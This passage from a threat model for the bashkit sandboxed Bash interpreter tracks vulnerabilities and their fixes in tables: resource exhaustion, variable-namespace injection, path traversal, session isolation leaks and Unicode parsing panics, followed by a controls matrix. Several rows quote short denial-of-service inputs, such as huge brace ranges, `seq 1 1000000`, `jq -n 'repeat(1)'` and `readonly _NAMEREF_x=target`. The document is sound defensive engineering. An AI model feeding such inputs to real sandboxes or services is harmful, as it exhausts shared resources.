| ~~TM-INJ-009~~ | ~~Internal variable namespace injection~~ | ~~Bypass readonly, manipulate interpreter~~ | `is_internal_variable()` check on every write path (**FIXED**) |
| ~~TM-INJ-012–015~~ | ~~Builtin bypass of is_internal_variable()~~ | ~~Unauthorized nameref/case attr injection via declare/readonly/local/export~~ | ~~Add is_internal_variable() check to all builtin insert paths~~ (**FIXED**) |
| ~~TM-DOS-043~~ | ~~Arithmetic panic in side-effect operations~~ | ~~Process crash (DoS) in debug mode~~ | ~~Wrapping arithmetic in compound assignment and prefix/postfix increment/decrement~~ (**FIXED**) |
| ~~TM-DOS-044~~ | ~~Lexer stack overflow on nested $()~~ | ~~Process crash (SIGABRT)~~ | Depth tracking in `read_command_subst_into`; nested-subst tests pass at depth 50 (**FIXED**) |

### Open (High Priority)

| Threat ID | Vulnerability | Impact | Recommendation |
|-----------|---------------|--------|----------------|
| ~~TM-DOS-031~~ | ~~ExtGlob exponential blowup~~ | ~~CPU exhaustion / stack overflow~~ | Recursion-depth cap in `glob_match_impl` (**FIXED**) |
| ~~TM-DOS-041~~ | ~~Brace expansion unbounded range~~ | ~~OOM DoS~~ | ~~Cap range size in try_expand_range()~~ (**FIXED**) |
| ~~TM-DOS-032~~ | ~~Tokio runtime per sync call (Python)~~ | ~~OS thread/fd exhaustion~~ | `Arc<Runtime>` per `PyBash`/`BashTool` instance (**FIXED**) |
| ~~TM-PY-023~~ | ~~Shell injection in deepagents.py~~ | ~~Command injection within VFS~~ | `shlex.quote` on every interpolated path (**FIXED**) |
| ~~TM-PY-024~~ | ~~Heredoc content injection in write()~~ | ~~Command injection within VFS~~ | `BASHKIT_EOF_<token_hex(8)>` per call (**FIXED**) |
| ~~TM-PY-025~~ | ~~GIL deadlock in execute_sync~~ | ~~Python process deadlock~~ | Every `rt.block_on` in lib.rs releases the GIL via `Python::allow_threads` (**FIXED**) |
| TM-ISO-004 | ~~Cross-session env pollution via jq~~ | ~~Session isolation breach~~ | ~~Same fix as TM-INF-013~~ (**FIXED**) |
| ~~TM-ESC-013~~ | ~~OverlayFs upper() exposes unlimited FS~~ | ~~VFS limit bypass~~ | Upper layer mirrors overlay limits (**FIXED**) |

### Open (Medium Priority)

| Threat ID | Vulnerability | Impact | Recommendation |
|-----------|---------------|--------|----------------|
| ~~TM-DOS-051~~ | ~~Custom YAML parser recursion~~ | ~~Stack overflow on deeply nested YAML~~ | Parser removed with the legacy `yaml` helper; `yq` is covered by TM-DOS-101 (**REMOVED**) |
| ~~TM-DOS-052~~ | ~~Template engine unbounded recursion~~ | ~~Stack overflow on deeply nested templates~~ | `depth` arg + `MAX_TEMPLATE_DEPTH = 100` cap (**FIXED**) |
| ~~TM-DOS-054~~ | ~~`glob --files` ExtGlob blowup~~ | ~~CPU exhaustion (same as TM-DOS-031)~~ | ~~Fix TM-DOS-031 covers this~~ (**FIXED**) |
| ~~TM-INJ-017~~ | ~~Unzip path traversal within VFS~~ | ~~Arbitrary VFS file overwrite~~ | `validate_extract_entry_path` rejects non-`Normal` components (**FIXED**) |
| ~~TM-INJ-018~~ | ~~Dotenv internal variable injection~~ | ~~Bypass readonly, manipulate interpreter~~ | `Dotenv::execute` skips internal-prefix keys (**FIXED**) |
| TM-INF-001 | Env vars may leak secrets | Information disclosure | Document caller responsibility |
| TM-INJ-008 | Terminal escapes in output | UI manipulation | Document sanitization need |
| ~~TM-INJ-010~~ | ~~Tar path traversal within VFS~~ | ~~Arbitrary VFS file overwrite~~ | archive.rs rejects entries that don't `starts_with(&extract_base)` (**FIXED**) |
| ~~TM-GIT-014~~ | ~~Git branch name path injection~~ | ~~VFS git repo corruption~~ | `refs.rs::valid_name` in `contrib/git` (**FIXED**) |
| TM-INF-014 | Real PID leak via $$ | Host information disclosure | Return virtual PID |
| ~~TM-INF-015~~ | ~~URL credentials in error messages~~ | ~~Credential leak~~ | `network/allowlist.rs::redact_url` (**FIXED**) |
| TM-INF-016 | Internal state in error messages | Info leak (paths, IPs, TLS) | Consistent Display format |
| TM-DOS-034 | ~~TOCTOU in append_file~~ | ~~VFS size limit bypass~~ | ~~Single write lock~~ (**FIXED**) |
| ~~TM-ISO-005~~ | ~~Session-level cumulative counter bypass~~ | ~~Unbounded aggregate resources across exec() calls~~ | `SessionLimits` struct (**FIXED**) |
| ~~TM-ISO-006~~ | ~~No per-instance variable/memory budget~~ | ~~Process OOM via unbounded HashMap growth~~ | `MemoryLimits` struct (**FIXED**) |
| ~~TM-DOS-035~~ | ~~OverlayFs limit check upper-only~~ | ~~Combined size limit bypass~~ | ~~Use compute_usage()~~ (**FIXED**) |
| ~~TM-DOS-036~~ | ~~OverlayFs usage double-count~~ | ~~Premature limit rejections~~ | ~~Subtract overrides~~ (**FIXED**) |
| ~~TM-DOS-037~~ | ~~OverlayFs chmod CoW bypass~~ | ~~Limit bypass via chmod~~ | ~~Route through check_write_limits~~ (**FIXED**) |
| ~~TM-DOS-038~~ | ~~OverlayFs incomplete whiteout~~ | ~~Deleted files remain visible~~ | ~~Check ancestor whiteouts~~ (**FIXED**) |
| ~~TM-DOS-039~~ | ~~Missing validate_path in VFS~~ | ~~Path validation gaps~~ | `validate_path()` in every InMemoryFs / OverlayFs / MountableFs method (**FIXED**) |
| TM-ESC-014 | ~~Custom builtins lost after first call~~ | ~~Security wrappers silently removed~~ | ~~Clone or Arc builtins~~ (**FIXED**) |
| ~~TM-PY-026~~ | ~~reset() discards security config~~ | ~~DoS protections removed~~ | `PyBash::reset` / `BashTool::reset` rebuild via `replace_live_bash_with_builder` (**FIXED**) |
| ~~TM-INJ-011~~ | ~~Cyclic nameref silent resolution~~ | ~~Read/write unintended variables~~ | `resolve_nameref()` visited-set cycle detection (**FIXED**) |
| ~~TM-PY-027~~ | ~~py_to_json unbounded recursion~~ | ~~Stack overflow~~ | `MAX_NESTING_DEPTH = 64` in `json_to_py_inner` / `py_to_json_inner` / MontyObject converters (**FIXED**) |
| ~~TM-DOS-040~~ | ~~Integer truncation on 32-bit~~ | ~~Size check bypass~~ | `usize::try_from(...).unwrap_or(usize::MAX)` (**FIXED**) |
| ~~TM-UNI-001~~ | ~~Awk parser byte-boundary panic on Unicode~~ | ~~Silent builtin failure on valid input~~ | Char-based program and option parsers (**FIXED**, issue #395) |
| ~~TM-UNI-002~~ | ~~Sed parser byte-boundary issues~~ | ~~Silent builtin failure on valid input~~ | ~~Audit and fix sed byte-indexing~~ The sed script parser is char-based end to end (`builtins/sed/script.rs`), so a multi-byte `s`/`y`/address delimiter is parsed rather than sliced at a byte offset. `fuzz_exec` now also rejects stderr reporting a *caught* panic (`internal error:`, `builtin failed unexpectedly`), which previously let these pass; seeds live in `sed_fuzz_scaffold_tests` and the `sed_fuzz` target (**FIXED**, issue #2427) |
| ~~TM-UNI-003~~ | ~~Zero-width chars in filenames~~ | ~~Invisible/confusable filenames~~ | ~~Extend `find_unsafe_path_char()`~~ (**FIXED**) |
| ~~TM-UNI-011~~ | ~~Tag characters in filenames~~ | ~~Invisible content in filenames~~ | ~~Extend `find_unsafe_path_char()`~~ (**FIXED**) |
| ~~TM-UNI-015~~ | ~~Expr `substr` byte-boundary panic~~ | ~~Silent failure on multi-byte substr~~ | Char-based `length`/`substr` (**FIXED**, issue #434) |
| ~~TM-UNI-016~~ | ~~Printf precision mid-char panic~~ | ~~Silent failure on multi-byte precision truncation~~ | No string slicing; `%s` precision counts bytes like Bash (**FIXED**, issue #435) |
| ~~TM-UNI-017~~ | ~~Cut/tr byte-level char set parsing~~ | ~~Multi-byte chars silently dropped in tr specs~~ | Character-aware sets and ranges (**FIXED**, issue #436) |
| ~~TM-UNI-018~~ | ~~Interpreter arithmetic byte/char confusion~~ | ~~Wrong operator detection on multi-byte expressions~~ | Byte-safe indexing (**FIXED**, issue #437, PR #474) |
| ~~TM-UNI-019~~ | ~~Network allowlist byte/char confusion~~ | ~~Wrong path boundary check on multi-byte URLs~~ | Byte offsets throughout (**FIXED**, issue #438, PR #475) |

### Open (From 2026-03 Deep Audit, New Findings)

| Threat ID | Vulnerability | Impact | Recommendation |
|-----------|---------------|--------|----------------|
| ~~TM-INJ-012~~ | ~~`declare` bypasses `is_internal_variable()`~~ | ~~Unauthorized nameref creation, case conversion injection~~ | ~~Add `is_internal_variable()` check~~ (**FIXED**) |
| ~~TM-INJ-013~~ | ~~`readonly` bypasses `is_internal_variable()`~~ | ~~Unauthorized nameref creation via `readonly _NAMEREF_x=target`~~ | ~~Add `is_internal_variable()` check~~ (**FIXED**) |
| ~~TM-INJ-014~~ | ~~`local` bypasses `is_internal_variable()`~~ | ~~Internal prefix injection in function scope~~ | ~~Add `is_internal_variable()` check~~ (**FIXED**) |
| ~~TM-INJ-015~~ | ~~`export` bypasses `is_internal_variable()`~~ | ~~Internal prefix injection via export~~ | ~~Add `is_internal_variable()` check~~ (**FIXED**) |
| ~~TM-INJ-016~~ | ~~`_ARRAY_READ_` prefix not in `is_internal_variable()`~~ | ~~Arbitrary array creation/overwrite via marker injection~~ | ~~Add `_ARRAY_READ_` prefix to `is_internal_variable()`~~ (**FIXED**) |
| TM-INF-017 | `set` and `declare -p` leak internal markers | Internal state disclosure (_NAMEREF_, _READONLY_, _UPPER_, _LOWER_) | Filter hidden names from output (verified by `security_audit_pocs::internal_variable_leak`, **MITIGATED**) |
| TM-INF-018 | Scripts see the host's clock or timezone | Timezone fingerprinting, timing correlation | `date` consults only virtual `ctx.env["TZ"]`: unset, empty, invalid, and path-style values resolve to UTC; valid static IANA zones select parsing/display rules (from `jiff-tzdb`, compiled into the binary), and so do POSIX rules, which are complete in themselves (without the dates of daylight saving time a fixed default holds, never the host's `posixrules`), and `-u` displays UTC. Timezone-naive `touch -t` stamps, `ls -l`, `stat` and `uptime` use the same `TZ`, never the host's zone. The CPython guest has no zones: its C library and `zoneinfo` ask the host imports `bashkit.tz_*`, which answer from the same code and the compiled-in data (#3304), and without `TZ` it is UTC. printf `%(fmt)T` shares `date`'s clock and `TZ` policy (`Date::strftime`), so it cannot bypass either. jq's `localtime`, `strflocaltime` and `now` use both as well (`builtins/jq/time.rs`); jaq-std would read the host's. File times, `git`, history, `touch`, `python3` on CPython, MCP mounts and SQLite read the same `SandboxClock` (`time_compat/sandbox_clock.rs`), reached as `Context::clock()`; SQLite's functions and `CURRENT_*` go through `builtins/sqlite/clock.rs`. A filesystem that the host supplies keeps its own times. `fixed_epoch(N)` freezes the instant; `epoch_offset(N)` shifts the real clock (mutually exclusive, last call wins). Without the `tzdata` feature there is no IANA database, so `date` reports that it cannot honour a named zone and exits 1 rather than silently formatting in UTC; the diagnostic omits the `TZ` value, which may itself be path-shaped. The fail-closed direction is unchanged in both builds: host timezone state is never consulted. Regression/security coverage: `date_timezone_tests`, `date_timezone_no_tzdata_tests`, `cpython_timezone_tests`, GNU-date differentials, `fileops.test::touch_t_sets_file_mtime`, `tm_inf_018_date`, `sandbox_clock_tests`, and `host_state_isolation_tests`, which runs the spec cases on two simulated hosts and scans the source for clock and environment reads. | **MITIGATED** |
| ~~TM-DOS-041~~ | ~~Brace expansion `{N..M}` unbounded range~~ | ~~OOM via `{1..999999999}`~~ | `MAX_STATIC_BRACE_RANGE = 100_000` parser-time check (`parser/budget.rs`, `BraceRangeTooLarge`); the runtime check uses the same 100,000 cap and fails the execution; it treated ranges over 10,000 as literal text (#3201) (**FIXED**) |
| ~~TM-DOS-042~~ | ~~Brace expansion combinatorial explosion~~ | ~~OOM/stack overflow via `{1..100}{1..100}{1..100}` (1M strings) or `{a,b}{a,b}...` (deep recursion)~~ | `expand_braces` caps total emitted strings (`MAX_BRACE_EXPANSION_TOTAL = 100_000`). The count cap alone was insufficient for comma-lists: it is only charged on recursion *return*, so the first DFS path descended one frame per group with the count still zero and stack-overflowed. Now also bounds recursion depth and cumulative output bytes (`MAX_EXPANSION_RESULT_BYTES`) and exceeding any of them fails the execution, with no partial result (**FIXED**) |
| ~~TM-DOS-043~~ | ~~Arithmetic overflow in side-effect evaluation~~ | ~~Panic (DoS) in debug mode via `((x+=1))` or boundary `++`/`--`~~ | ~~Use wrapping arithmetic for every side-effect operation~~ (**FIXED**) |
| ~~TM-DOS-044~~ | ~~Lexer `read_command_subst_into` stack overflow~~ | ~~Process crash (SIGABRT) via ~50 nested `$()` in double-quotes~~ | ~~Add depth parameter to `read_command_subst_into()`~~ (**FIXED**) |
| ~~TM-DOS-045~~ | ~~OverlayFs `symlink()` bypasses all limits~~ | ~~Unlimited symlink creation despite `max_file_count`~~ | `check_write_limits()` + `validate_path()` in symlink path (**FIXED**) |
| ~~TM-DOS-046~~ | ~~MountableFs has zero `validate_path()` calls~~ | ~~Path validation completely bypassed for mounted filesystems~~ | `MountableFs::validate_path` runs before every delegation (**FIXED**) |
| ~~TM-DOS-047~~ | ~~InMemoryFs `copy()` skips limit check when dest exists~~ | ~~Total VFS bytes can exceed `max_total_bytes`~~ | ~~Always call `check_write_limits()`, accounting for size delta~~ (**FIXED**) |
| ~~TM-DOS-048~~ | ~~InMemoryFs `rename()` overwrites dirs, orphans children~~ | ~~VFS corruption, orphaned entries consume memory but are unreachable~~ | ~~Check dest type in `rename()`, reject file-over-directory per POSIX~~ (**FIXED**) |
| ~~TM-DOS-049~~ | ~~`collect_dirs_recursive` has no depth limit~~ | ~~Deep recursion on VFS trees~~ | Capped using `FsLimits::max_path_depth` (**FIXED**) |
| ~~TM-DOS-050~~ | ~~`parse_word_string` uses default parser limits~~ | ~~Caller-configured tighter limits ignored for parameter expansion~~ | ~~Propagate limits through `parse_word_string()`~~ (**FIXED**) |
| ~~TM-PY-028~~ | ~~BashTool.reset() in Python drops security config~~ | ~~Resource limits silently removed after reset~~ | `BashTool::reset` rebuilds via `replace_live_bash_with_builder` matching `PyBash::reset` (**FIXED**) |
| TM-PY-031 | ContextVar capture may include sensitive state | `copy_context()` snapshots all caller ContextVars, not just intended ones | Accepted: same semantics as `asyncio.Task` context inheritance; caller controls what is set |

### Open (From 2026-03 Blackbox Security Testing)

| Threat ID | Vulnerability | Impact | Recommendation |
|-----------|---------------|--------|----------------|
| ~~TM-DOS-056~~ | ~~`source` self-recursion stack overflow~~ | ~~Process crash (SIGABRT)~~ | ~~`source` shares the function call-depth counter~~ (**FIXED**) |
| ~~TM-DOS-057~~ | ~~`sleep` bypasses execution timeout~~ | ~~CPU/time exhaustion in all sleep forms~~ | ~~`tokio::time::timeout` wrapper around exec(), not cooperative check~~ (**FIXED**) |
| ~~TM-DOS-058~~ | ~~Single-builtin unbounded output~~ | ~~OOM via `seq 1 1000000`~~ | ~~`max_stdout_bytes` / `max_stderr_bytes` in ExecutionLimits~~ (**FIXED**) |
| ~~TM-INJ-019~~ | ~~`unset` removes readonly variables~~ | ~~Integrity bypass, readonly protection defeated~~ | ~~Check readonly attribute in unset before removal~~ (**FIXED**) |
| ~~TM-INJ-020~~ | ~~`declare` overwrites readonly variables~~ | ~~Integrity bypass, `declare X=new` overwrites `readonly X=old`~~ | ~~Check readonly attribute in declare assignment path~~ (**FIXED**) |
| ~~TM-INJ-021~~ | ~~`export` overwrites readonly variables~~ | ~~Integrity bypass, `export X=new` overwrites `readonly X=old`~~ | ~~Check readonly attribute in export assignment path~~ (**FIXED**) |
| ~~TM-ISO-021~~ | ~~EXIT trap leaks across `exec()` calls~~ | ~~Trap from exec N fires in exec N+1~~ | `reset_transient_state()` clears `traps` (**FIXED**) |
| ~~TM-ISO-022~~ | ~~`$?` leaks across `exec()` calls~~ | ~~Exit code from previous exec visible to next~~ | `reset_transient_state()` zeroes `last_exit_code` (**FIXED**) |
| TM-ISO-023 | `set -e` leaks across `exec()` calls | Unexpected abort, `set` options from previous exec affect next exec | `SET_OPTION_VARS` cleared in `reset_transient_state()` (**FIXED**) |
| ~~TM-ISO-024~~ | ~~`$?` leaks into VFS subprocess~~ | ~~False `set -e` failures in VFS script subprocess~~ | `execute_script_content` resets `last_exit_code` / `nounset_error` (**FIXED**) |
| ~~TM-INT-007~~ | ~~Binary stream corruption~~ | ~~NUL/high bytes lost across pipelines and redirects~~ | Byte-native `StreamData` transport (**FIXED**) |
| ~~TM-DOS-044~~ | ~~Nested `$()` stack overflow (regression)~~ | ~~SIGABRT at depth ~50 despite #492 fix~~ | Shared AST depth, heap-owned child parsers and outlined nonrecursive frames; depth-50, hard-cap and shell-recovery tests pass on default 2 MiB threads (**FIXED**) |
| TM-DOS-088 | Command substitution OOM via state cloning | OOM at depth N (memory ≈ N × state_size) | Dedicated `max_subst_depth` limit (default 32), separate from `max_function_depth`, **FIXED** via #1088 |
| TM-DOS-089 | Command substitution stack overflow via inlined futures | SIGABRT at ~20-30 nested $() levels | Box::pin `expand_word` and `execute_cmd_subst` to cap per-level stack, **FIXED** via #1089 |
| ~~TM-DOS-090~~ | ~~`shuf` unbounded range/repeat materialization~~ | ~~OOM/CPU via huge `--input-range`/`--head-count` before stdout truncation~~ | Sample ranges without full collection; reject over-limit output pre-allocation; `shuf_resource_tests` cover huge range `-n 1` and repeat caps (**FIXED**) |
| TM-DOS-091 | SQLite `.dump` cumulative output bypass | `.dump` built the full schema+rows string before checking `max_output_bytes`; an attacker controlling many tables/rows could cause memory to grow far beyond the configured output cap | `bounded_append()` helper enforces the cap after each schema line and each INSERT row; `dispatch()` receives the *remaining* budget (`max_output_bytes - stdout.len()`) from `run_statements`, **FIXED** via #1869 |
| TM-DOS-149 | SQLite connection cache retention | File-backed engines retain memory across invocations, including when persistence fails | Bound the session cache to eight connections and discard engines after failed persistence, **MITIGATED** |
| TM-DOS-092 | Subshell snapshot amplification | Deeply nested `( ... )` keeps CoW state snapshots and call-stack clones alive | `max_subshell_depth` counter (default 32) bounds live explicit subshell snapshots | **MITIGATED** |
| TM-DOS-093 | jq unbounded generator OOM/hang | `jq -n 'repeat(1)'` / `range(0;1e18)`, the jaq result loop appended every value to an in-memory string with no byte/value/deadline cap; jaq's iterator is synchronous so the async execution timeout cannot preempt it. jq is a core builtin (no opt-in gate) | Cap accumulated output at the caller's `max_stdout_bytes` and poll `ExecutionDeadline::is_expired()` every 4096 values, aborting with a clean error (`builtins/jq/mod.rs`), **FIXED** |
| TM-DOS-146 | CLI host-stdin memory ingestion unbounded | One-shot `bashkit -c` reads the host's stdin into memory before execution; an unbounded producer (`yes \| bashkit -c …`) would grow the buffer without limit | Read through `Take` at `MAX_STDIN_BYTES` + 1 and reject over-cap input with a clear error; skipped entirely when stdin is a terminal; `--no-stdin` opts out (`crates/bashkit-cli/src/main.rs`), **FIXED** |
| TM-DOS-094 | Persistent command history memory DoS | Long-lived Bash instances can retain, serialize, and list unbounded command history across many `exec()` calls | `ExecutionLimits` caps history entries, retained history bytes, and history output bytes; persisted saves append deltas unless compaction is required, **FIXED** |
| TM-DOS-095 | Multi-component glob cross-product amplification | Per-component pathname expansion walks a candidate set that multiplies at every glob component, so a wide tree plus a pattern like `/*/*/*/*` can materialize far more candidates than the tree has leaves | `expand_glob` rejects patterns deeper than `FsLimits::max_path_depth` and truncates the live candidate set to `FsLimits::max_file_count` after each component (`interpreter/glob.rs`), **FIXED** |
| TM-DOS-096 | Aggregate execution-budget refresh | Nested substitutions, pipelines, traversal, builtin/runtime interpreters, archive expansion, and host callbacks each relied on independent ceilings, letting mixed workloads repeatedly restart resource accounting inside one request | `ExecutionBudget` is created once per host `exec_with_options`, cloned into parser/interpreter descendants and execution extensions, and monotonically meters aggregate work, aggregate input, and live intermediate leases. A builtin is charged for its own stdin on entry and for the part of the shell's inherited stdin it consumes afterwards (a shared view of input already charged when read), so a loop body's commands no longer each pay for the whole rest of the input (#3144). Stdin is leased once, by whoever made it resident (a redirect, a pipe buffer); the consuming builtin is charged input bytes and work for it but no second live lease, and reading a process substitution moves its capture and lease to the reader (#3164). Any ceiling, deadline, or cancellation poisons the shared request while existing subsystem limits remain enforced. `cd` borrows CDPATH entries, searches one candidate at a time, reserves path/normalization workspace before allocation, charges candidate-length work, yields every 64 candidates, and gates filesystem awaits on cancellation/deadlines; bounded `cdpath_*` regressions cover the former eager candidate amplification, **MITIGATED** |
| TM-DOS-097 | Contradictory execution-profile limits | A host supplies a profile whose single-file quota exceeds its total VFS quota, requests an AST depth above the parser hard cap, or configures a zero runtime budget and assumes the ineffective value is enforced | `ExecutionProfileBuilder::build()` validates cross-field invariants and compiled-feature support before a profile can reach `BashBuilder`; typed named profiles are valid by construction, **MITIGATED** |
| TM-DOS-098 | Suspended host-call retention or request accumulation | An untrusted script repeatedly invokes an event-backed builtin, or the host never resumes a yielded request, retaining interpreter and request data indefinitely | The sequential interpreter can reach only one call at a time; a capacity-one channel adds backpressure; the existing command, aggregate-budget, output, and wall-clock limits remain in force; the execution future runs on an independent task wherever the target has a spawner, so the deadline fires and the timed-out session is dropped without another host poll (a non-JS wasm embedder has no executor, so enforcement there waits for the next poll, `host_call.rs`); a timed-out execution is never recoverable through `into_bash`, and dropping `ExecutionHandle` aborts the driver and releases all retained state rather than exposing a partially unwound interpreter, **MITIGATED** |
| TM-DOS-099 | `time -f/-o` report amplification bypasses output limits | A large attacker-controlled format repeats expanding fields and writes the result to the VFS instead of stderr | Report rendering is capped by `ExecutionLimits::max_stderr_bytes` before either stderr emission or VFS write; invalid/over-limit reports do not replace an existing `-o` target, **MITIGATED** |
| TM-DOS-100 | jq control-character normalization amplification | A jq JSON string consisting of literal controls expands sixfold when each byte becomes `\u00XX`; an unmetered compatibility copy can exhaust memory or CPU before strict parsing | The jq-only normalizer charges input-length work before its single pass, borrows unchanged input, and acquires/grows a shared live-intermediate lease before every allocation growth (`builtins/jq/input.rs`), **MITIGATED** |
| TM-DOS-101 | yq structured-data amplification | YAML aliases, YAML/JSON nesting, multi-document floods, filters, and output format expansion are all attacker-controlled | A pre-deserialization lexical pass rejects aliases without misclassifying quoted or block scalar content; real parsers with recursion/depth caps, aggregate budgets, shared jaq work/deadline/output controls, and a final rendered-output cap; integration tests cover alias bombs plus YAML+JSON depth/document/input/output bounds, proptest composes arbitrary YAML+filters, and `yq_fuzz` covers stdin/in-place format paths, **MITIGATED** |
| TM-DOS-102 | Archive decoder allocation-before-check | A small gzip/bzip2 stream makes the decoder output buffer allocate beyond live-memory or filesystem quotas before the post-growth size check runs | Decoder chunks validate absolute/ratio bounds and acquire a shared execution-budget lease before `try_reserve_exact` and copy; corrupt, truncated, CRC-invalid, ratio-bomb, and live-budget tests fail closed, **MITIGATED** |
| TM-DOS-103 | Post-allocation resource charging | Archive/compression and other growing buffers could call `reserve`/`extend` before taking a live-byte lease; concurrent `fetch_add` accounting could also wrap or transiently overcommit the ceiling | `BudgetedVec`/`BudgetedBytes` and `BudgetedString` own their `ExecutionBudgetLease`, charge planned capacity before `try_reserve_exact`, roll back on allocation/error, and release on drop. CAS admission rejects overflow and concurrent overcommit. Archive creation, extraction/list output, gzip/bzip2 encoders, decompression, `od`, and every `fmt` output path use the builders. `StdStreamsFs` capture uses the same builders with stdout/stderr ceilings before write/append and combined collection, charges work/checks cancellation on every write, and retains admitted byte/text leases through redirects and hooks. Its stdin snapshot/read copies and stream-copy temporary reads are admitted before copying/loading; ordinary filesystem operations retain pass-through semantics (`fs::std_streams::tests`, `dev_fd_path_tests`). `fmt` charges generated indentation/prefix bytes before copying and optimal-fit search steps against the shared work/cancellation/deadline budget; formatter errors propagate instead of being discarded (`fmt_resource_tests`). Tar `-T`/`--files-from` leases raw list reads before VFS loading, retains budget-owned names/vector capacity, decodes lossy UTF-8 directly into admitted storage, and charges bytes/lines/decoding work; bounded allocation regressions include nonexistent names, repeated lists, stdin, and session recovery. Shell diagnostic names are bounded to 1,024 UTF-8 bytes before copying; prefix rewriting and its cached lossy text use these builders before routing, retain both leases through routing/hooks, and charge work/check cancellation and deadlines during scanning and emission. `diagnostic_prefix_tests` covers small-budget amplification across capture, streaming and redirects, plus recovery. `od` rejects widths above 65,536 bytes before layout arithmetic (including empty input), pads only a single <= 8-byte field on the stack, uses u64 padding products for 32-bit safety, and charges input/field rendering work; `od_resource_tests` cover huge-width rejection, boundary formatting, live/work budgets, and subsequent execution, A stream stores valid UTF-8 once (its own text view) and keeps a leased lossy copy only beside invalid bytes; geometric growth is clipped to the budget's free room, never below the bytes required (#3164). **MITIGATED** |
| TM-DOS-104 | Pipeline stderr aggregation exceeds the configured output cap before final truncation | A pipeline with many stderr-producing stages can accumulate their combined diagnostics in memory | The pipeline aggregate stops appending at `max_stderr_bytes` and propagates its truncation signal to the final result, **MITIGATED** |
| TM-DOS-106 | Zip creation allocation-before-check | `zip` recursively collected complete file contents and encoded its output before acquiring live-byte leases, allowing transient allocations above the configured intermediate-memory ceiling | Zip traversal collects paths only; each VFS file size is leased before `read_file`, leases remain live with the entries, and archive encoding uses `BudgetedBytes` to charge capacity before growth — **MITIGATED** |
| TM-DOS-108 | CLI host-stdin read can stall before execution | A producer keeps the one-shot CLI's stdin pipe open while idle or trickles fewer than 10 MiB, so the pre-execution read never reaches EOF or the byte cap | Read stdin on a dedicated thread and bound the wait with the selected execution timeout; timeout exits with a diagnostic suggesting `--no-stdin`, while the existing byte cap remains enforced — **MITIGATED** |
| TM-DOS-112 | `sed r` output amplification | A script can read the complete stdin after every input line, synchronously growing output quadratically inside the sed engine before any interpreter-level truncation applies | Every sed sink (stdout, `w`/`W` files, in-place edits) is a `BudgetedString` that leases capacity from the shared live-intermediate budget (`max_live_intermediate_bytes`) *before* growing, and a refused lease becomes `sed: <error>` with exit 1. The stdout *capture* cap is deliberately not a sink limit: sed output is routinely piped onward or redirected to a file, neither of which is captured stdout, so bounding sinks by it truncated ordinary transformations (#2455). Regression tests: `sed_resource_tests` — **MITIGATED** |

Compound command output follows TM-DOS-103. So does text written to a saved
copy of fd 1 or 2 while it waits for the shell that owns it
(`output_waiting_in_a_scope_is_within_the_live_byte_budget`). Command sequences, lists, loops,
conditions, and finished jobs reserve capacity for raw bytes and cached text
against the shared live-intermediate memory budget before appending. Top-level
capture and routed lists retain only the configured byte prefixes and report
truncation. Shell consumers such as redirects receive complete byte streams
within the live-memory budget.

Streaming builtin pipe reads also follow TM-DOS-096: each read consumes the
shared input/work budget and polls request cancellation/deadlines. Delimited
record assembly, returned record copies, `cat` accumulation and `tr` whole-input
collection use capacity-owning buffers before growth (TM-DOS-103). Input
process-substitution captures keep their byte-storage leases attached to their
shared descriptors. `streaming_audit_tests` covers small-budget rejection and
recovery; bounded pipe queues do not imply that record storage is bounded.

Command-local input redirection storage also follows TM-DOS-103: canonical
file metadata and bounded device sizes are admitted before opening/reading;
cached text and fd copies use capacity-owning builders. Leases remain attached
to fd slots and surviving stdin, including failure and replacement paths.
Open process-substitution input uses its owner's buffered length before the
read copy, not POSIX pipe stat's zero size; its descriptive `pipe:[N]` link is
not canonicalized as a VFS target. The original buffered owner is unchanged.
Canonical resolution only identifies device ceilings; actual stat/open/read
use the original path through the configured VFS, preserving its symlink policy.
If canonical lookup lacks synthetic mount parents, the original backend path's
stat still decides read size/existence before allocation; non-NotFound lookup
errors remain visible.
Tiny `input_admission_tests` and `input_redirection_*` fixtures cover the
read/open ordering, byte fidelity, error typing and lifetime contracts.
This does not certify backend-internal allocation or persistent/coprocess fd
storage; a custom backend's reported read size remains a trusted contract.

### Accepted (Low Priority)

| Threat ID | Vulnerability | Impact | Rationale |
|-----------|---------------|--------|-----------|
| TM-DOS-025 | Regex backtracking | CPU exhaustion | Linear-time `regex` engine by default; fancy-regex paths (`grep -P`, grep back-references, `sed`) capped by `FANCY_BACKTRACK_LIMIT` |
| TM-UNI-004 | Zero-width chars in variable names | Variable confusion | Matches Bash behavior |
| TM-UNI-006 | Homoglyph filenames | Visual confusion | Impractical to fully detect |
| TM-UNI-008 | Normalization bypass | Duplicate filenames | Matches Linux FS behavior |
| TM-UNI-014 | Bidi overrides in script source | Trojan Source | Scripts are untrusted by design |

---

## Security Controls Matrix

| Control | Threat IDs | Implementation | Tested |
|---------|------------|----------------|--------|
| Input size limit (10MB) | TM-DOS-001 | `limits.rs` | Yes |
| Command limit (10K) | TM-DOS-002, TM-DOS-004, TM-DOS-019 | `limits.rs` | Yes |
| Loop limit (10K) | TM-DOS-016, TM-DOS-017 | `limits.rs` | Yes |
| Total loop limit (1M) | TM-DOS-018 | `limits.rs` | Yes |
| Function depth (default 16, ceiling 100, 16 on wasm) | TM-DOS-020, TM-DOS-021 | `limits.rs` | Yes |
| Parser timeout (5s) | TM-DOS-024 | `limits.rs` | Yes |
| Parser fuel (100K ops) | TM-DOS-024 | `limits.rs` | Yes |
| AST depth limit (100) | TM-DOS-022 | `limits.rs` | Yes |
| Child parser limit propagation | TM-DOS-021 | `parser/mod.rs` | Yes |
| Arithmetic depth limit (50) | TM-DOS-026 | `interpreter/mod.rs` | Yes |
| Builtin parser depth limit (100) | TM-DOS-027 | `builtins/awk/parser.rs`, `builtins/jq/` | Yes |
| Execution timeout (30s) | TM-DOS-023 | `limits.rs` | Yes |
| Builtin output pre-allocation caps | TM-DOS-058, TM-DOS-090 | `limits.rs`, `builtins/shuf.rs` | Yes |
| Shared request execution budget | TM-DOS-096 | `limits.rs`, `parser/mod.rs`, `interpreter/mod.rs`, high-risk builtins/runtimes | Yes |
| Pre-allocation buffer admission | TM-DOS-103 | `limits.rs`, `fs/std_streams.rs`, `stream.rs`, `builtins/archive.rs` | Yes |
| Persistent custom fd cap | TM-DOS-063 | `limits.rs`, `interpreter/mod.rs` | Yes |
| Command hash table entry cap and retained-byte leases | TM-DOS-129 | `builtins/introspect.rs` | Yes |
| Array/arith report caps (32 levels, 64 KiB, 256 chars) | TM-DOS-130 | `interpreter/arithmetic.rs`, `interpreter/mod.rs`, `interpreter/expansion.rs` | Yes |
| `$HISTFILE` read cap (`max_input_bytes`), history list caps | TM-DOS-131 | `interpreter/history.rs` | Yes |
